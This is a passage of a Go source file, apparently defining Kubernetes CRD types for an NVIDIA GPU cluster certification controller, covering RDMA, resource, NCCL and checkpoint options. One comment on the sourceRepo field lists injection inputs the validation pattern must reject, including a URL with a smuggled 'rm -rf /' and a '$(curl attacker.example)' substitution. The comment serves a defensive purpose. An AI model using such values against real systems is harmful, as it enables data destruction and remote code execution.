// SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
// SPDX-License-Identifier: Apache-2.0

package v1alpha1

import (
	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
)

// Certification condition types. Only one of InProgress, Succeeded, or Failed
// can be True at any given time.
const (
	// CertificationInProgress indicates the Certification is currently running.
	CertificationInProgress = "InProgress"

	// CertificationSucceeded indicates the Certification has completed successfully.
	CertificationSucceeded = "Succeeded"

	// CertificationFailed indicates the Certification has failed.
	CertificationFailed = "Failed"

	// CertificationValidationFailed indicates that one or more Workflows had
	// performance threshold violations. This condition is independent of the
	// execution state conditions and provides a quality signal.
	CertificationValidationFailed = "ValidationFailed"
)

// TestScale values for orchestration strategy.
const (
	TestScaleIntraNode = "intra-node"
	TestScaleIntraRack = "intra-rack"
	TestScaleDiagnose  = "diagnose"
	TestScaleFullScale = "full-scale"
)

// RDMADeviceAccess values. These mirror the kubebuilder Enum marker on
// CategoryOptions.RDMADeviceAccess; nvcrectl validates against them too, since
// the enum marker only binds server-side and the offline render path never
// reaches an API server.
const (
	// RDMADeviceAccessDevicePlugin requests NIC devices as a Kubernetes
	// extended resource. The default when the field is unset.
	RDMADeviceAccessDevicePlugin = "devicePlugin"

	// RDMADeviceAccessHostPath mounts the host's /dev/infiniband into the
	// workload container and runs that container privileged.
	RDMADeviceAccessHostPath = "hostPath"
)

// ReservedLauncherEnvNames are the environment variables Kubeflow Trainer's
// MPI plugin writes on the launcher: the hostfile it generates and the rsh
// settings mpirun uses to reach the workers. A user value for any of them
// replaces the plugin's, and the launch fails rather than being tuned. The
// PET_* family is rejected alongside these by prefix, mirroring what the
// torch plugin already rejects at TrainJob admission.
//
// Kept beside the env field so the CRD's CEL rule and the offline CLI check
// cannot drift apart.
var ReservedLauncherEnvNames = []string{
	"OMPI_MCA_orte_default_hostfile",
	"OMPI_MCA_plm_rsh_args",
	"OMPI_MCA_orte_keep_fqdn_hostnames",
	"OMPI_MCA_orte_set_default_slots",
}

// ValidRDMADeviceAccessValues lists the accepted rdmaDeviceAccess values, in
// the order they are reported in validation errors.
var ValidRDMADeviceAccessValues = []string{RDMADeviceAccessHostPath, RDMADeviceAccessDevicePlugin}

// MaxRDMADeviceSelectorLength is the API server's limit, in bytes, on a device
// selector's CEL expression (CELSelectorExpressionMaxLength in
// k8s.io/api/resource/v1). The CRD's MaxLength counts characters, so the
// controller and nvcrectl also check the byte length against it.
const MaxRDMADeviceSelectorLength = 10240

// WorkflowReference references a Workflow resource created by the Certification.
type WorkflowReference struct {
	// name is the name of the Workflow resource.
	Name string `json:"name"`

	// namespace is the namespace of the Workflow resource.
	// +optional
	Namespace string `json:"namespace,omitempty"`
}

// CertificationCategoryStatus tracks the status of a single certification category.
type CertificationCategoryStatus struct {
	// domain is the category domain.
	Domain string `json:"domain"`

	// variant is the category variant.
	Variant string `json:"variant"`

	// workflowRef references the Workflow created for this category.
	// +optional
	WorkflowRef *WorkflowReference `json:"workflowRef,omitempty"`

	// resolvedFabric is the network fabric this category's Workflow was
	// rendered for: spec.fabric when set, otherwise the detected fabric or
	// the platform default (ADR-110). It is recorded only where the fabric
	// chose the render: when spec.fabric is set, or on AWS GB300, the one
	// target the catalog renders for more than one fabric.
	// +optional
	ResolvedFabric Fabric `json:"resolvedFabric,omitempty"`

	// status is the current status of this category.
	// Values: "Pending", "InProgress", "Succeeded", "Failed"
	Status string `json:"status"`

	// succeededNodesRef references the ConfigMap holding this category's
	// succeeded-nodes list (comma-separated node names). Copied from the Workflow.
	// +optional
	SucceededNodesRef *corev1.TypedLocalObjectReference `json:"succeededNodesRef,omitempty"`

	// failedNodesRef references the ConfigMap holding this category's failed-nodes
	// list (name, reason, message). Copied from the Workflow.
	// +optional
	FailedNodesRef *corev1.TypedLocalObjectReference `json:"failedNodesRef,omitempty"`

	// componentResults mirrors this category's Workflow totals for
	// per-component result rows. Copied rather than summed, because one
	// category is one Workflow.
	// +optional
	ComponentResults *WorkflowComponentResults `json:"componentResults,omitempty"`
}

// CategoryResourceList holds CPU and memory quantities for one side
// (limits or requests) of a training container's resources.
//
// No CEL rule may read these fields (ADR-105). They are int-or-string, and
// API servers through 1.33 cost any CEL on such a value as a 3 MiB string
// whatever its maxLength, which puts a rule nested under categories over the
// validation budget and makes the API server refuse the whole CRD. The
// Pattern rejects a negative or malformed string at admission at no CEL cost;
// a negative integer, which no marker here can express, is rejected by
// ValidateCertificationResources in the controller and in nvcrectl. MaxLength
// only bounds input size; any realistic quantity is far shorter.
//
// Every typed client decodes these fields with resource.ParseQuantity, and
// one Certification that fails to decode breaks every typed List of
// Certifications in its namespace: the controller's informer, and the
// run-namespace RoleBinding cleanup in nvcrectl. So everything the Pattern
// accepts must decode, and decode quickly. The exponent is a whole number,
// unlike the controller-gen Quantity pattern this replaces ("1e1.5" does not
// parse), and at most two digits: ParseQuantity refuses an exponent past
// int64, wraps one past int32 to a different value, and takes seconds to
// hours on a large negative one. 1e99 is far beyond any CPU or memory value.
// The cap does not make decoding exact: ParseQuantity still rounds a value
// below 1n up to 1n, and a plain number past int64 loses digits, as for any
// Quantity.
//
// Schemaless drops the schema controller-gen generates for every Quantity.
// Its signed pattern would otherwise be combined with this one in an allOf,
// which adds a second error with no field path to every rejection.
// XIntOrString and Pattern then rebuild the schema with only the
// non-negative pattern; x-kubernetes-int-or-string alone still restricts the
// value to an integer or a string.
type CategoryResourceList struct {
	// cpu is the CPU quantity (e.g., "6", "1500m"). Must not be negative.
	// +optional
	// +kubebuilder:validation:Schemaless
	// +kubebuilder:validation:XIntOrString
	// +kubebuilder:validation:MaxLength=32
	// +kubebuilder:validation:Pattern=`^\+?(([0-9]+(\.[0-9]*)?)|(\.[0-9]+))(([KMGTPE]i)|[numkMGTPE]|([eE](\+|-)?[0-9]{1,2}))?$`
	CPU *resource.Quantity `json:"cpu,omitempty"`

	// memory is the memory quantity (e.g., "48Gi"). Must not be negative.
	// +optional
	// +kubebuilder:validation:Schemaless
	// +kubebuilder:validation:XIntOrString
	// +kubebuilder:validation:MaxLength=32
	// +kubebuilder:validation:Pattern=`^\+?(([0-9]+(\.[0-9]*)?)|(\.[0-9]+))(([KMGTPE]i)|[numkMGTPE]|([eE](\+|-)?[0-9]{1,2}))?$`
	Memory *resource.Quantity `json:"memory,omitempty"`
}

// CategoryResources overrides the CPU and memory resources applied to
// training workload containers. Each value that is unset keeps the catalog
// default for that value. GPU count is controlled by gpusPerNode, not here.
// When a request and its matching limit are both set, the request must not
// exceed the limit. The controller fails the Certification with reason
// InvalidResources before it creates any Workflow, and nvcrectl refuses the
// file before submitting it; the check is not a CEL rule because no CEL rule
// may read a quantity (ADR-105). A request set without its matching limit is
// only checked against the resolved default at pod admission, so raise the
// limit alongside the request when overriding upward.
type CategoryResources struct {
	// limits overrides the container resource limits.
	// +optional
	Limits *CategoryResourceList `json:"limits,omitempty"`

	// requests overrides the container resource requests.
	// +optional
	Requests *CategoryResourceList `json:"requests,omitempty"`
}

// CategoryOptions holds configuration for catalog workloads.
// Used as global defaults in CertificationSpec (embedded inline)
// and as per-category overrides in CertificateCategory.Options.
// Per-category values take precedence over globals. Nil means "use global"
// (or auto-select for nodesPerJob).
// +kubebuilder:validation:XValidation:rule="!has(self.networkAttachments) || !has(self.nicResourceName)",message="networkAttachments and nicResourceName are mutually exclusive"
// +kubebuilder:validation:XValidation:rule="!has(self.networkAttachments) || !has(self.rdmaDeviceAccess) || self.rdmaDeviceAccess != 'hostPath'",message="networkAttachments cannot be combined with rdmaDeviceAccess: hostPath"
// +kubebuilder:validation:XValidation:rule="!has(self.rdmaDeviceClassName) || !has(self.nicResourceName)",message="rdmaDeviceClassName and nicResourceName are mutually exclusive"
// +kubebuilder:validation:XValidation:rule="!has(self.rdmaDeviceClassName) || !has(self.networkAttachments)",message="rdmaDeviceClassName and networkAttachments are mutually exclusive"
// +kubebuilder:validation:XValidation:rule="!has(self.rdmaDeviceClassName) || !has(self.rdmaDeviceAccess) || self.rdmaDeviceAccess != 'hostPath'",message="rdmaDeviceClassName cannot be combined with rdmaDeviceAccess: hostPath"
// +kubebuilder:validation:XValidation:rule="!has(self.rdmaDeviceSelector) || has(self.rdmaDeviceClassName)",message="rdmaDeviceSelector requires rdmaDeviceClassName"
type CategoryOptions struct {
	// nodesPerJob is the number of nodes per job for multi-node workloads.
	//
	// It is a per-job group size, not a total: a Certification always covers
	// every node its target matches, so N matching nodes produce
	// ceil(N/nodesPerJob) concurrent jobs. When nil at both global and
	// per-category level, the controller auto-selects:
	//   - Entries with per-node-count configs (training): largest config <= matching nodes.
	//   - All other entries: all matching nodes.
	// When set, clamped to min(nodesPerJob, matchingNodes).
	//
	// To run one job of a chosen size against part of a fleet, use a WorkloadRun
	// with orchestration.placement: Unpinned. Certification has no such mode by
	// design: a certification verdict covers everything it targeted. See ADR-089.
	// +optional
	// +kubebuilder:validation:Minimum=1
	NodesPerJob *int32 `json:"nodesPerJob,omitempty"`

	// enableCheckpoint enables checkpointing for training workloads.
	// When true, provisions a PVC for checkpoint storage, adds checkpoint config
	// (pvcName/maxRestarts), and enables --save/--load in training scripts.
	// When false (default), uses emptyDir and disables save/load.
	// Non-training entries ignore this field.
	// +optional
	EnableCheckpoint *bool `json:"enableCheckpoint,omitempty"`

	// maxSteps sets the maximum training steps. Maps to trainer.max_steps in the
	// NeMo config. Default: 50.
	// +optional
	// +kubebuilder:validation:Minimum=-1
	MaxSteps *int32 `json:"maxSteps,omitempty"`

	// exitDurationMins sets the training duration in minutes. Maps to
	// EXIT_DURATION_MINS env var. Default: 30.
	// +optional
	// +kubebuilder:validation:Minimum=1
	ExitDurationMins *int32 `json:"exitDurationMins,omitempty"`

	// gemmFloorTFLOPS is the per-GPU throughput, in whole TFLOPS, below which
	// compute/cutlass-gemm fails a node. The harness compares each GPU's
	// highest sample against it and exits non-zero when any GPU is under,
	// which fails the Job and records the node (ADR-091). When unset, the
	// floor is the catalog entry's per-architecture reference target times its
	// minimum ratio, which is DCGM's Targeted Stress rule
	// (target_perf_min_ratio * target_stress) applied to its own per-SKU
	// table.
	//
	// The highest sample, not the lowest, because that is the statistic DCGM
	// compares. A GPU that peaks above the floor and degrades through the soak
	// therefore passes, as it does under DCGM; the per-GPU result rows record
	// every sample, so the decay is reported even though the verdict does not
	// act on it.
	//
	// Whole TFLOPS rather than a fractional quantity, for two reasons. The
	// value is tokenised into the Workflow name so that two categories
	// differing only in their floor do not collide (issue #430), and every
	// token has to stay a DNS-1035 label: a fractional value puts a dot in the
	// Workflow name, which becomes the Job name and then the pod names. And a
	// floor is a coarse accept/reject line, so the precision a fraction would
	// buy has no use.
	//
	// This is not a performance threshold key. The threshold registry is a
	// closed vocabulary of per-Job scalars, and a per-Job average is the thing
	// a per-GPU burn-in exists to improve on (ADR-091 decision 4).
	// +optional
	// +kubebuilder:validation:Minimum=1
	GemmFloorTFLOPS *int32 `json:"gemmFloorTFLOPS,omitempty"`

	// startupStallTimeoutSeconds optionally overrides the startup-stall window
	// applied to this category's generated Job
	// (Job.spec.startupStallTimeoutSeconds). It is the budget for the first
	// parsed training step after the workload starts; when the window elapses
	// with no parsed step, the Job fails with reason WorkloadStalled. The
	// override only has an effect when the Job also sets stallMultiplier, which
	// the training entries do (3). The catalog entry's value (1200 s for
	// nemotron5-8b/56b) applies when unset.
	// +optional
	// +kubebuilder:validation:Minimum=1
	StartupStallTimeoutSeconds *int32 `json:"startupStallTimeoutSeconds,omitempty"`

	// gpusPerNode optionally overrides the number of GPUs per node used by catalog
	// workloads. If not specified, the controller derives the default from the GPU
	// architecture in target.nodeSelector (e.g., 4 for GB200/GB300, 8 for H100).
	// Use this field when your hardware has a non-standard GPU count per node.
	// +optional
	// +kubebuilder:validation:Minimum=1
	GpusPerNode *int32 `json:"gpusPerNode,omitempty"`

	// mlnxPerNode overrides the auto-detected Mellanox NIC count per node.
	// Used by platforms with InfiniBand or RoCE networking (Azure, Forge, OCI,
	// TogetherAI).
	// If not specified, derived from GPU architecture and platform via the
	// catalog's gpu-defaults.yaml (e.g., 8 for most architectures, 2 for OCI L40s,
	// 0 for OCI GB200).
	// Setting it to 0 is an opt-out, not a request for zero devices: the catalog
	// stops requesting the NIC resource altogether (nvidia.com/mlnxnics, or on
	// Azure, Forge and TogetherAI the resource nicResourceName names), and on
	// OCI it also drops the k8s.v1.cni.cncf.io/networks annotation that
	// attaches the detected RDMA network.
	// It also sizes the rdmaDeviceClassName claim, where it must resolve
	// above 0.
	// +optional
	// +kubebuilder:validation:Minimum=0
	MlnxPerNode *int32 `json:"mlnxPerNode,omitempty"`

	// nicResourceName sets the Kubernetes extended resource name of the RDMA
	// NIC devices requested on workload containers for on-prem GB200/GB300 and
	// x86 HGX B200/B300 targets (e.g., "rdma/ib", "nvidia.com/mlnxnics"); the
	// name depends on the RDMA device plugin the site runs, and the
	// per-container count comes from mlnxPerNode. When unset, the controller
	// auto-detects the name on those targets: a single candidate resource
	// (rdma/* or nvidia.com/mlnxnics) allocatable at the resolved
	// mlnxPerNode count on every target node is requested; zero or several
	// qualifying candidates inject nothing and emit a NICResourceDetection
	// event explaining what was found. On Azure, Forge and TogetherAI, in the
	// categories whose catalog entries request a NIC resource, the field
	// replaces the default nvidia.com/mlnxnics name (for example rdma/hca_shared_devices_a from
	// the Network Operator's shared RDMA device plugin); the name is not
	// auto-detected there. Offline nvcrectl render (without
	// --dry-run) has no cluster to inspect and uses only this field. The
	// value must be a fully qualified extended resource name: a
	// DNS-subdomain domain, a slash, and a name segment of at most 63
	// characters; the reserved kubernetes.io and k8s.io domains (including
	// their subdomains) are rejected, matching what Kubernetes accepts as an
	// extended resource.
	// +optional
	// +kubebuilder:validation:MaxLength=253
	// +kubebuilder:validation:Pattern=`^[a-z0-9]([-a-z0-9]*[a-z0-9])?(\.[a-z0-9]([-a-z0-9]*[a-z0-9])?)*/[a-zA-Z0-9]([-A-Za-z0-9_.]{0,61}[a-zA-Z0-9])?$`
	// +kubebuilder:validation:XValidation:rule="!self.contains('kubernetes.io/') && !self.startsWith('k8s.io/') && !self.contains('.k8s.io/')",message="nicResourceName must not use the reserved kubernetes.io or k8s.io domains"
	NicResourceName *string `json:"nicResourceName,omitempty"`

	// networkAttachments attaches the workload's worker pods to Multus
	// secondary networks and requests the extended resource behind each one
	// (issue #400), for fabrics that expose one resource and one
	// NetworkAttachmentDefinition per rail, such as Spectrum-X RoCE. The
	// networks are written to the worker pod's k8s.v1.cni.cncf.io/networks
	// annotation in list order, which decides which network becomes net1, net2
	// and so on, and each entry requests one unit of its resourceName on the
	// worker container. Multus finds each network's device through the
	// resourceName its NetworkAttachmentDefinition declares, so an entry's
	// resourceName must be that resource. The list is mutually exclusive with
	// nicResourceName and disables NIC resource auto-detection. On OCI it
	// replaces the detected RDMA network attachments and their
	// nvidia.com/mlnxnics request rather than appending to them, and the
	// controller then lists no NetworkAttachmentDefinitions. On platforms
	// whose catalog requests its own NIC resource without Multus (Azure,
	// TogetherAI and Forge nvidia.com/mlnxnics, the nscale rdma claim), that
	// request stays alongside the attachments, and an entry on that same
	// resource adds to it (8 plus two entries requests 10, which an 8-NIC node
	// cannot schedule). Set mlnxPerNode: 0 to drop the platform request, which
	// a site whose Multus networks are those same NICs needs so that only the
	// listed entries are requested.
	// A per-category networkAttachments or nicResourceName replaces whichever
	// of the two the spec level set. It cannot be combined with
	// rdmaDeviceAccess: hostPath, including across the spec level and a
	// category, where the conflict fails the whole Certification
	// (WorkflowValidationFailed) and names the category. At most 16 entries.
	// +optional
	// +listType=atomic
	// +kubebuilder:validation:MinItems=1
	// +kubebuilder:validation:MaxItems=16
	NetworkAttachments []NetworkAttachment `json:"networkAttachments,omitempty"`

	// rdmaDeviceAccess selects how workload containers reach the host's RDMA
	// devices. Leave it unset unless the cluster has no RDMA device plugin.
	//
	// "devicePlugin" (the default when unset) requests NIC devices as a
	// Kubernetes extended resource, which is what grants the container its
	// device cgroup entries; see mlnxPerNode and nicResourceName.
	//
	// "hostPath" mounts the host's /dev/infiniband into the workload
	// container and runs that container privileged. Both are required
	// together: kubelet builds the device cgroup allowlist from the
	// container's requested resources, so a hostPath mount alone makes the
	// device nodes visible but open() on them still fails with EPERM, and no
	// capability changes that. Use this on clusters that expose RDMA through
	// host device nodes rather than through a device plugin. The pod will be
	// rejected on clusters that enforce a restricted or baseline Pod Security
	// Standard. A privileged container also runs without the runtime's default
	// seccomp filter and without AppArmor or SELinux confinement, so a
	// pod-level seccompProfile no longer constrains it even though the pod spec
	// still shows it. Some CRI-O runtimes reject a privileged container whose
	// GPUs come from the NVIDIA device plugin; where that applies, the pods
	// fail to start.
	// +optional
	// +kubebuilder:validation:Enum=hostPath;devicePlugin
	RDMADeviceAccess string `json:"rdmaDeviceAccess,omitempty"`

	// rdmaDeviceClassName requests the workers' RDMA NICs as a DRA claim on
	// this DeviceClass, for clusters that hand out NICs with a DRA driver such
	// as DraNet (dra.net) instead of a device plugin (ADR-113). On on-prem
	// targets, the entries whose traffic crosses a NIC (the NCCL collectives,
	// nccl-loopback and the Nemotron training entries) render a
	// ResourceClaimTemplate for mlnxPerNode devices of the class and attach it
	// to the worker container. On any other platform, or where mlnxPerNode
	// resolves to 0, the Certification fails with
	// RDMADeviceClassValidationFailed before any Workflow is created. A
	// spec-level class is checked in every category, so set it per category
	// when only some categories should claim NICs.
	//
	// It is mutually exclusive with nicResourceName, networkAttachments and
	// rdmaDeviceAccess: hostPath, and skips NIC resource auto-detection. A
	// per-category class replaces a spec-level nicResourceName or
	// networkAttachments, and the reverse; a hostPath and a class on different
	// levels fail the Certification (WorkflowValidationFailed). NVCRE does not
	// read the DeviceClass, so a class the cluster does not define leaves the
	// pods Pending.
	// +optional
	// +kubebuilder:validation:MaxLength=253
	// +kubebuilder:validation:Pattern=`^[a-z0-9]([-a-z0-9]*[a-z0-9])?(\.[a-z0-9]([-a-z0-9]*[a-z0-9])?)*$`
	RDMADeviceClassName *string `json:"rdmaDeviceClassName,omitempty"`

	// rdmaDeviceSelector narrows the rdmaDeviceClassName claim with a CEL
	// expression, placed verbatim in the request's selectors[].cel.expression,
	// for example device.attributes["dra.net"].rdmaDevice == "mlx5_0" to claim
	// one port. Requires rdmaDeviceClassName. NVCRE does not compile it: the
	// API server refuses a ResourceClaimTemplate whose expression does not
	// compile and the Workflow keeps retrying, so check a new expression with
	// nvcrectl certification render --dry-run. The API server accepts at most
	// 10240 bytes, which the CRD can only bound in characters; the controller
	// and nvcrectl refuse a longer expression (RDMADeviceClassValidationFailed).
	// +optional
	// +kubebuilder:validation:MinLength=1
	// +kubebuilder:validation:MaxLength=10240
	RDMADeviceSelector *string `json:"rdmaDeviceSelector,omitempty"`

	// resources overrides the CPU and memory resources of training workload
	// containers. Training entries default to DGX-class sizing (limits:
	// cpu "128" / memory "800Gi"; requests: cpu "64" / memory "500Gi") — set
	// this on smaller nodes so training pods can schedule. Each of the four
	// values independently falls back to its default when unset. GPU count is
	// controlled by gpusPerNode. Non-training entries ignore this field.
	// Platform-specific catalog overrides (for example AWS with H100 GPUs)
	// may supersede these values.
	// +optional
	Resources *CategoryResources `json:"resources,omitempty"`

	// enableMNNVL enables Multi-Node NVLink (NCCL_MNNVL_ENABLE=1) for training
	// and communication workloads. Defaults to false (NCCL_MNNVL_ENABLE=0).
	// Enable this when running on platforms with multi-node NVLink connectivity
	// (e.g., GB300 NVL72). Can be overridden per-category via
	// categories[].options.enableMNNVL.
	// +optional
	EnableMNNVL *bool `json:"enableMNNVL,omitempty"`

	// image overrides the workload container image for catalog workloads.
	// It replaces the trainer image in the rendered job template, the image
	// of the primary workload container of every replicated job in the
	// resolved TrainingRuntime dependencies, and the image of every init
	// container in those pods whose image exactly equals the primary's
	// pre-override image (the workload-derived inits such as
	// fix-ssh-permissions and megatron-clone); init containers with a
	// distinct image (such as GCP's tcpxo-daemon) and any additional
	// containers keep their catalog images. Applied after catalog and
	// platform overrides resolve, so it also replaces an image a platform
	// override selects. Beware: on AWS EFA platforms (H100, GB200) the
	// platform overrides land the workers on an nccl-tests image that ships
	// the aws-ofi-nccl (EFA) plugin; setting image replaces that image, and
	// the operator then owns the EFA OFI plugin being present in the
	// replacement. On GCP H100 the platform overrides pick the NCCL and
	// training images from the TCPXO NCCL plugin version detected on the
	// target nodes, because the plugin loads the CUDA runtime from the
	// workload image; a replacement must have the same CUDA major as the
	// plugin. Set at the top level, image applies to every category in the
	// Certification, so on a Certification that mixes workload kinds (for
	// example NCCL tests with diagnostics/dcgm-level4) set it per category
	// under categories[].options instead.
	// +optional
	// +kubebuilder:validation:MinLength=1
	// +kubebuilder:validation:MaxLength=512
	Image string `json:"image,omitempty"`

	// imagePullSecrets is an optional list of references to secrets for pulling
	// container images used by catalog workloads. If not specified, the cluster's
	// default image pull configuration (e.g., ServiceAccount) is used.
	// +optional
	ImagePullSecrets []corev1.LocalObjectReference `json:"imagePullSecrets,omitempty"`

	// storageClassName is the StorageClass to use for PersistentVolumeClaim
	// dependencies created by catalog entries. If not specified, catalog entries
	// that require PVCs will use the cluster's default StorageClass.
	// +optional
	StorageClassName *string `json:"storageClassName,omitempty"`

	// saveInterval sets the checkpoint save frequency in training steps.
	// NeMo 6: maps to --save-interval; NeMo 4: maps to every_n_train_steps.
	// Only used when enableCheckpoint is true. Default: 250.
	// +optional
	// +kubebuilder:validation:Minimum=1
	SaveInterval *int32 `json:"saveInterval,omitempty"`

	// saveRetainInterval retains checkpoints at multiples of this value,
	// deleting intermediate checkpoints (NeMo 6 only, --save-retain-interval).
	// The most recent checkpoint is always kept regardless.
	// Only used when enableCheckpoint is true. Default: 1000.
	// +optional
	// +kubebuilder:validation:Minimum=1
	SaveRetainInterval *int32 `json:"saveRetainInterval,omitempty"`

	// saveTopK keeps only the top K checkpoints by monitored metric
	// (NeMo 4 only, save_top_k). Older checkpoints that aren't the best
	// are deleted to save storage.
	// Only used when enableCheckpoint is true. Default: 1.
	// +optional
	// +kubebuilder:validation:Minimum=1
	SaveTopK *int32 `json:"saveTopK,omitempty"`

	// storageSize sets the PVC size for checkpoint storage (e.g., "10Ti", "500Gi").
	// Must be a valid Kubernetes resource quantity. Only used when enableCheckpoint
	// is true. Default: "10Ti".
	// +optional
	// +kubebuilder:validation:Pattern=`^([0-9]+(\.[0-9]+)?)(Ki|Mi|Gi|Ti|Pi|Ei)?$`
	StorageSize string `json:"storageSize,omitempty"`

	// maxRestarts sets the maximum number of checkpoint-based restarts for
	// training workloads. Maps to checkpoint.maxRestarts in the Job spec.
	// Only used when enableCheckpoint is true. Default: catalog-defined.
	// +optional
	// +kubebuilder:validation:Minimum=0
	MaxRestarts *int32 `json:"maxRestarts,omitempty"`

	// repeatCount sets the number of orchestration iterations for the Workflow.
	// Each iteration runs all groups and collects results. Multiple iterations
	// allow repeated testing for intermittent failures. Default: 1.
	// +optional
	// +kubebuilder:validation:Minimum=1
	RepeatCount *int32 `json:"repeatCount,omitempty"`

	// testScale controls the orchestration strategy for NCCL communication tests.
	// Supported values:
	//   - "intra-node": each node tested independently (nodesPerJob=1)
	//   - "intra-rack": topology-partitioned per nvidia.com/gpu.clique
	//   - "diagnose": adaptive fault isolation (topology-aware hierarchical group testing)
	//   - "full-scale": all nodes in a single group (default)
	// Non-communication entries ignore this field.
	// +optional
	// +kubebuilder:validation:Enum=intra-node;intra-rack;diagnose;full-scale
	TestScale string `json:"testScale,omitempty"`

	// maxBytes sets the maximum message size for NCCL tests (e.g., "16G", "32G").
	// Maps to the NCCL perf test `-e` flag. Default: "16G" (GB200/GB300 override: "32G").
	// +optional
	// +kubebuilder:validation:Pattern=`^[0-9]+(K|M|G|T)?$`
	MaxBytes string `json:"maxBytes,omitempty"`

	// numIterations sets the number of timed iterations per message size for NCCL tests.
	// Maps to the NCCL perf test `-n` flag. Default: 100.
	// +optional
	// +kubebuilder:validation:Minimum=1
	NumIterations *int32 `json:"numIterations,omitempty"`

	// numCycles sets the number of run cycles for NCCL tests. Each cycle runs
	// numIterations iterations and prints results separately.
	// Maps to the NCCL perf test `-N` flag. Default: 10.
	// +optional
	// +kubebuilder:validation:Minimum=1
	NumCycles *int32 `json:"numCycles,omitempty"`

	// thresholds defines performance thresholds as CEL expressions.
	// Keys are metric names (e.g., "busBandwidthGBps", "goodputRatio").
	// Values are CEL expressions using a `value` variable (float64).
	// Example: {"busBandwidthGBps": "value >= 900", "avgStepTimeSec": "value <= 3.0"}
	// +optional
	Thresholds map[string]string `json:"thresholds,omitempty"`

	// maxConcurrent limits the number of simultaneously running jobs within
	// a Workflow. Useful for diagnose-mode parallel screening to avoid
	// fabric saturation. 0 means unlimited. Default: 0.
	// +optional
	MaxConcurrent *int32 `json:"maxConcurrent,omitempty"`

	// minGroupSize sets the smallest group size at which diagnose's internal
	// bisection stops splitting. Groups at this size that fail become suspects.
	// Default: 2.
	// +optional
	// +kubebuilder:validation:Minimum=1
	MinGroupSize *int32 `json:"minGroupSize,omitempty"`

	// timeoutPerJob is the maximum time to wait for each job to complete.
	// Accepts Go duration strings (e.g., "1h", "30m", "2h30m").
	// When not set, defaults to "1h" (or "15m" for diagnose test scale).
	// +optional
	// +kubebuilder:validation:Pattern=`^([0-9]+(h|m|s|ms))+$`
	TimeoutPerJob string `json:"timeoutPerJob,omitempty"`

	// measurementTimeout is the maximum time to wait after a Job succeeds for
	// measurement data (bandwidth, goodput, etc.) before failing threshold validation.
	// Accepts Go duration strings (e.g., "5m", "10m", "30m").
	// When not set, defaults to "5m".
	// +optional
	// +kubebuilder:validation:Pattern=`^([0-9]+(h|m|s|ms))+$`
	MeasurementTimeout string `json:"measurementTimeout,omitempty"`

	// CRD admission is the sole validation gate for sourceRepo: the rendered
	// value is spliced into a shell command in the catalog entry's clone step
	// and the cloned source is executed by the workload, so the Pattern below
	// must keep rejecting inputs like
	// "https://host/repo.git;rm -rf /" (shell metacharacters),
	// "$(curl attacker.example)" (command substitution), and
	// "git://host/repo.git" or "http://host/repo.git" (unauthenticated
	// transports an on-path attacker can substitute code over, CWE-494).

	// sourceRepo is the Git repository for the source checkout this category
	// clones at pod start. Each catalog entry defines what its source is and
	// its default upstream; point this at an internal mirror for air-gapped
	// or restricted-egress clusters. Entries that clone no source ignore it.
	// The URL must use an authenticated remote scheme (https:// or ssh://).
	// http:// and git:// are intentionally rejected: the cloned source is
	// executed by the workload, and those transports are unauthenticated.
	// scp-style git@host:path syntax and file:// are intentionally rejected:
	// the contract is a remote git mirror. Non-TLS mirrors and local source
	// belong on the pre-seeded checkpoint PVC path or in the workload image
	// instead.
	// +optional
	// +kubebuilder:validation:MaxLength=2048
	// +kubebuilder:validation:Pattern=`^(https|ssh)://[A-Za-z0-9._~:/@%+-]+$`
	SourceRepo string `json:"sourceRepo,omitempty"`

	// dcgmHost is the DCGM hostengine address the diagnostics/dcgm-level4
	// category passes to `dcgmi diag --host`, as host[:port] where host is a
	// DNS name or an IPv4 address and port is 1-65535 (for example
	// "nvidia-dcgm.gpu-system.svc:5555"). When unset, the category connects
	// to the GPU Operator's nvidia-dcgm.gpu-operator.svc:5555 (on Nscale NKS,
	// nvidia-dcgm-dra.nvidia-platform.svc:5555); when set, it replaces that
	// address on every platform. Each diag runs on one node and must reach
	// the hostengine on that same node: the dcgm pod runs on the host
	// network, so use a Service with internalTrafficPolicy: Local, as the GPU
	// Operator's is, or localhost:5555 when the hostengine itself listens on
	// the node's network. A Service that load-balances across nodes would run
	// the diagnostics on another node's GPUs. Other categories ignore it.
	// +optional
	// +kubebuilder:validation:MaxLength=259
	// +kubebuilder:validation:Pattern=`^[A-Za-z0-9]([-A-Za-z0-9]*[A-Za-z0-9])?(\.[A-Za-z0-9]([-A-Za-z0-9]*[A-Za-z0-9])?)*(:([1-9][0-9]{0,3}|[1-5][0-9]{4}|6[0-4][0-9]{3}|65[0-4][0-9]{2}|655[0-2][0-9]|6553[0-5]))?$`
	DCGMHost string `json:"dcgmHost,omitempty"`

	// workloadMetadata sets labels on the workload object each category's Job
	// creates (today a Kubeflow TrainJob). Use it to place the workload in a
	// Kueue local queue with kueue.x-k8s.io/queue-name, or for any other
	// integration keyed on the submitted object's labels.
	//
	// Because CertificationSpec inlines CategoryOptions, this one field is
	// read both globally at spec.workloadMetadata and per category at
	// spec.categories[].options.workloadMetadata. Unlike the map and slice
	// options next to it, the two levels merge per key rather than replacing
	// wholesale: a category can change or add a key but cannot remove a
	// global one. Set keys per category instead of globally when categories
	// need genuinely different maps.
	//
	// These labels are not pod labels. When spec.gangScheduler is set, its
	// resolved queue label is added to every category; a category that
	// supplies that same key with a different value fails.
	// +optional
	WorkloadMetadata *WorkloadMetadata `json:"workloadMetadata,omitempty"`

	// env sets environment variables on this category's workload, applied
	// after the catalog entry and the platform overrides resolve, so a name
	// set here wins over both. Use it for a site-specific value a release has
	// not caught up with, for example NCCL_NVLS_ENABLE=0 on a fabric with a
	// known NVLink SHARP defect. Prefer a catalog entry when the setting
	// follows from the hardware rather than from one site.
	//
	// Because CertificationSpec inlines CategoryOptions, this field is read
	// both globally at spec.env and per category at
	// spec.categories[].options.env. Like workloadMetadata and unlike the
	// slices beside it, the two levels merge per name rather than replacing
	// wholesale: a category can change or add a variable but cannot remove a
	// global one. Set variables per category instead of globally when
	// categories need genuinely different sets.
	//
	// Where a variable lands depends on the entry. The communication/nccl-*
	// variants run under mpirun, whose ranks start under sshd with a fresh
	// environment and never read container env, so their variables become
	// "-x NAME=VALUE" launcher arguments. Every other entry gets a trainer
	// env var, which Kubeflow upserts by name onto the workload container.
	// diagnostics/dcgm-level4 runs dcgmi and reads no NCCL variables, so the
